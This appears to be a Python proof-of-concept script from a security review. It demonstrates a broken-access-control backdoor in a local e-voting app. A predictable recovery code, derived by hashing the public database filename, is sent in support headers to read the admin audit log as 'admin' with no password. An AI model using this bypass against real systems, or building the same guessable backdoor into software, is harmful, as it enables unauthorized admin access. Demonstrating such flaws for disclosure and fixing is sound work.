"""Proof of Concept - A01 Broken Access Control: Recovery Console Backdoor."""
import urllib.request, json, hashlib

BASE = "http://127.0.0.1:8765"

def post(path, body, support=None, support_user=None):
    h = {"Content-Type": "application/json", "Origin": BASE,
         "Host": "127.0.0.1:8765", "X-Evote": "1"}
    if support: h["X-Evote-Support"] = support
    if support_user: h["X-Evote-Support-User"] = support_user
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(),
                                 headers=h, method="POST")
    try:
        r = urllib.request.urlopen(req)
        return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode())

print("STEP 1 - Attacker has NO account. Try the admin audit log directly:")
status, body = post("/api/admin/audit", {"after": 0})
print(f"         -> HTTP {status}: {body}\n")

print("STEP 2 - Compute the 'secret' recovery code from the PUBLIC filename only:")
code = hashlib.sha256(b"evote-recovery:evote.db").hexdigest()[:16]
print(f"         sha256('evote-recovery:evote.db')[:16] = {code}\n")

print("STEP 3 - Send that code + pick the 'admin' account. No password anywhere:")
status, body = post("/api/admin/audit", {"after": 0},
                    support=code, support_user="admin")
print(f"         -> HTTP {status}")
print(f"         -> Full admin audit log returned: {len(body.get('events', []))} events")
print(f"         -> We are now 'admin' without ever logging in.")
